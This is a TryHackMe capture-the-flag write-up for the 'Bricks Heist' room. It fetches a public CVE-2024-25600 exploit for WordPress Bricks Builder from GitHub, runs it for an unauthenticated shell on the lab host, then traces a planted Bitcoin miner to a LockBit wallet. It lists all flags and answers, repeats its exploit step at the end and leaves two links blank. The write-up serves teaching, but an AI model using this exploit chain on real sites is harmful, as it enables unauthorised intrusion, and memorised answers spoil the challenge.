# TryHack3M: Bricks Heist — TryHackMe Writeup

**Challenge:** TryHack3M: Bricks Heist  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** tryhackme.com/room/tryhack3mbricksheist  
**Target OS:** Linux  
**Writeup by:** zham  
**Tags:** web  

---

## Description

“Crack the code, command the exploit! Dive into the heart of the system with just an RCE CVE as your key.”

A web challenge centered on exploiting **CVE-2024-25600**, an unauthenticated Remote Code Execution (RCE) vulnerability in the WordPress **Bricks Builder** theme version 1.9.6 and below. After gaining a shell through the web exploit, the goal switches to Linux forensics — investigating the compromised server to uncover a hidden cryptominer planted by a threat actor.

## Prerequisites

- TryHackMe AttackBox or Kali Linux with VPN connected
- Tools: curl, python3, xxd, base64
- A blockchain explorer:

## All Flags Summary

| Question | Answer |
|---|---|
| Hidden .txt file | THM{fl46_650c844110baced87e1606453b93f22a} |
| Suspicious process | nm-inet-dialog |
| Service name | ubuntu.service |
| Log file name | inet.conf |
| Wallet address | bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa |
| Threat group | LockBit |

## Attack Chain Summary

```bash
Add bricks.thm to /etc/hosts
   |
curl https://bricks.thm -> identify Bricks Builder + extract nonce
   |
CVE-2024-25600 exploit -> unauthenticated RCE via REST API
   |
Shell as apache user
   |
ls /data/www/default -> find hidden .txt file -> Flag 1
   |
systemctl list-units -> ubuntu.service running nm-inet-dialog
   |
ls /lib/NetworkManager/ -> inet.conf miner log
   |
xxd + base64 decode ID field -> Bitcoin wallet address
   |
blockchain.com -> connected wallet -> OFAC sanctions -> LockBit
```

## Tools Used

| Tool | Purpose |
|---|---|
| curl | Fingerprint target and extract nonce |
| python3 + exploit.py | Exploit CVE-2024-25600 |
| systemctl | Enumerate running services |
| xxd | Decode hex string from miner log |
| base64 -d | Decode base64 wallet address |
| blockchain.com | Trace wallet to threat group |

## Key Takeaways

- **Nonces can be harvested from page source** — CVE-2024-25600 only needs the WordPress nonce, no credentials required
- **Always****ls****the web root after getting a shell** — flags and sensitive files are often sitting right there
- **Malware hides in plain sight** — nm-inet-dialog and inet.conf look like legitimate NetworkManager files at first glance
- **Always check service descriptions** — “TRYHACK3M” as a service description is an obvious indicator of compromise
- **Multi-layer encoding****is common in malware** — the wallet was hex-encoded then base64-encoded inside a fake config file
- **Blockchain is public and permanent** — even after removing malware, the wallet address is forever traceable to known threat actors

## Step 1: Add the Target to /etc/hosts

I add the machine IP to my hosts file so I can reach it by domain name. I replace the IP with the machine IP assigned by TryHackMe.

![Terminal session showing the solve](assets/TryHack3M-Bricks-Heist/session.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "10.49.166.9 bricks.thm" | sudo tee -a /etc/hosts
```

## Step 2: Fingerprint the Target

I curl the site to see what is running on it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -k https://bricks.thm
```

I look through the HTML output for two things.

First, the Bricks Builder theme version — found in the CSS link:

```bash
bricks-frontend-css?ver=1704844350
```

This confirms the site uses **Bricks Builder**, which is vulnerable to CVE-2024-25600.

Second, the nonce value — found in the JavaScript section:

```bash
"nonce":"90f8528b59"
```

The nonce is required by the exploit. The exploit script extracts it automatically, but it is good to know where it comes from.

## Step 3: Exploit CVE-2024-25600

**What is CVE-2024-25600?** It is an unauthenticated RCE in the Bricks Builder REST API. An attacker can send a specially crafted request to /wp-json/bricks/v1/render_element with the nonce and execute any PHP command on the server with no login needed.

I download the public exploit script from GitHub.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -k -s https://raw.githubusercontent.com/Chocapikk/CVE-2024-25600/main/exploit.py -o /tmp/exploit.py
```

Then I run it against the target.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ python3 /tmp/exploit.py --url https://bricks.thm --payload-type code --only-rce --pretty
[*] Nonce found: 90f8528b59
[+] https://bricks.thm is vulnerable to CVE-2024-25600. Command output: apache
[!] Shell is ready, please type your commands UwU
#
```

I now have a shell running as the apache user on the server.

## Step 4: Find the Hidden Flag

I list the web root directory to look for anything unusual.

```bash
# ls /data/www/default
```

I see a file with a long hex name:

```bash
650c844110baced87e1606453b93f22a.txt
```

/data/www/default is the default web root on this server. The challenge says there is a hidden .txt file in the web folder so listing the web root is the first thing I check. I read the file.

```bash
# cat /data/www/default/650c844110baced87e1606453b93f22a.txt
THM{fl46_650c844110baced87e1606453b93f22a}
```

**Flag 1 (Hidden .txt file):****THM{fl46_650c844110baced87e1606453b93f22a}**

## Step 5: Find the Suspicious Process and Service

I list all currently running services to spot anything unusual.

```bash
# systemctl list-units --type=service --state=running
```

I see ubuntu.service with the description **“TRYHACK3M”** — this is clearly not a real Ubuntu service. I inspect it.

```bash
# systemctl cat ubuntu.service
[Unit]
Description=TRYHACK3M
[Service]
Type=simple
ExecStart=/lib/NetworkManager/nm-inet-dialog
Restart=on-failure
```

The process /lib/NetworkManager/nm-inet-dialog is disguised to look like a real NetworkManager binary but it does not exist in any real NetworkManager installation. It is malware.

**Suspicious process:****nm-inet-dialog** **Service name:****ubuntu.service**

## Step 6: Find the Miner Log File

The fake process is stored in /lib/NetworkManager/. I check that folder.

```bash
# ls /lib/NetworkManager/
```

I see a file called inet.conf. It looks like a normal network config file but is actually the **Bitcoin miner’s log** stored alongside the fake process to avoid detection. I read it.

```bash
# cat /lib/NetworkManager/inet.conf
2024-04-08 10:46:04,743 [*] Status: Mining!
2024-04-08 10:46:08,745 [*] Bitcoin Miner Thread Started
ID: 5757314e65474e59...
```

**Log file:****inet.conf**

## Step 7: Decode the Wallet Address

The log file has a repeated ID: field containing a long encoded string. It is encoded in two layers — first hex, then base64. I decode it with one command.

```bash
# cat /lib/NetworkManager/inet.conf | grep "ID:" | head -1 | awk '{print $2}' | xxd -r -p | base64 -d
```

- grep "ID:" finds the line with the wallet
- awk '{print $2}' extracts just the hex string
- xxd -r -p converts hex to text which is base64
- base64 -d decodes base64 to the final wallet address
```bash
bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa
```

The address appears duplicated in the output — I take the first copy only.

**Wallet address:****bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa**

## Step 8: Identify the Threat Group

I go to  and search the wallet bc1qyk79fcp9hd5kreprce89tkh4wrtl8avt4l67qa. I look at the transaction history and find a connected wallet: bc1q5jqgm7nvrhaw2rh2vk0dk8e4gg5g373g0vz07r. I Google that second wallet address and it appears in the **US Treasury OFAC sanctions list** attributed to **LockBit**.

**Threat group:****LockBit**

## Step 3: Exploit CVE-2024-25600 (Get a Shell)

**What is CVE-2024-25600?**
It is an unauthenticated RCE in the Bricks Builder REST API. An attacker can send a specially crafted request to `/wp-json/bricks/v1/render_element` with the nonce and execute any PHP command on the server — no login needed.

**Download the public exploit script:**

```bash
curl -k -s https://raw.githubusercontent.com/Chocapikk/CVE-2024-25600/main/exploit.py -o /tmp/exploit.py
```

**Run it:**

```bash
python3 /tmp/exploit.py --url https://bricks.thm --payload-type code --only-rce --pretty
```

**Expected output:**

```
[*] Nonce found: 90f8528b59
[+] https://bricks.thm is vulnerable to CVE-2024-25600. Command output: apache
[!] Shell is ready, please type your commands UwU
#
```

You now have a shell running as the `apache` user on the server.

---
